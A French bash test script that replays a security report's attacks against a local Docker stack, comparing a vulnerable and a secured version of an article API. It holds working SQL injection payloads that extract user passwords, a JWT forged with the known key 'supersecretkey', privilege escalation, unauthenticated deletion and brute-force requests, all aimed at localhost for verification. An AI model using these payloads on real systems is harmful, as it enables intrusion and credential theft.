#!/bin/bash
# Rejoue les attaques du rapport contre une stack Docker déjà démarrée.
# Usage : bash tests/attaques.sh [http://localhost:4001/api]
# Lancer une fois sur la version vulnérable, une fois sur la version sécurisée
# (une seule stack à la fois : elles partagent les ports 4000 et 4001).
# Aucune dépendance à Node ni à MySQL : seulement curl et openssl.

B=${1:-http://localhost:4001/api}

echo "##### Cible : $B #####"
j(){ curl -s -m 10 -w "  [HTTP %{http_code}]" "$@"; echo; }

# Jeton HS256 forgé avec la clé connue du dépôt (supersecretkey), signé avec openssl
b64url(){ openssl base64 -A | tr '+/' '-_' | tr -d '='; }
forge_admin_token(){
  local h p s
  h=$(printf '%s' '{"alg":"HS256","typ":"JWT"}' | b64url)
  p=$(printf '%s' '{"id":2,"role":"admin"}' | b64url)
  s=$(printf '%s.%s' "$h" "$p" | openssl dgst -sha256 -hmac 'supersecretkey' -binary | b64url)
  printf '%s.%s.%s' "$h" "$p" "$s"
}

echo "T1 SQLi recherche (UNION vers users):"
j -X POST $B/articles/search -H 'Content-Type: application/json' -d "{\"title\":\"x' UNION SELECT id,username,password,id,created_at FROM users-- -\"}" | cut -c1-300

echo "T2 SQLi commentaire sans compte (ligne injectée):"
j -X POST $B/articles/1/comments -H 'Content-Type: application/json' -d "{\"content\":\"x'), (1, 1, 'INJECTED')-- -\",\"user_id\":1}"

echo "T3 Liste des utilisateurs sans authentification:"
j $B/users | cut -c1-200

echo "T4 Élévation de privilège (anonyme, role=admin):"
j -X PUT $B/users/2 -H 'Content-Type: application/json' -d '{"username":"user","email":"user@example.com","password":"user","role":"admin"}'

echo "T5 Login : mot de passe renvoyé dans la réponse ?"
j -X POST $B/auth/login -H 'Content-Type: application/json' -d '{"email":"admin@example.com","password":"admin"}' | cut -c1-260

echo "T6 Jeton admin forgé avec la clé connue, puis suppression d'un article:"
TOKEN=$(forge_admin_token)
j -X DELETE $B/articles/2 -H "Authorization: Bearer $TOKEN"

echo "T8 Suppression de commentaire sans authentification (commentaire id 1):"
j -X DELETE $B/comments/1
echo "T7 Brute force : 6 tentatives de connexion (en dernier : T5 consomme aussi le quota ; attendu après T5 : 401 x4 puis 429 x2) :"
for i in 1 2 3 4 5 6; do curl -s -o /dev/null -w "%{http_code} " -X POST $B/auth/login -H 'Content-Type: application/json' -d '{"email":"admin@example.com","password":"mauvais"}'; done; echo

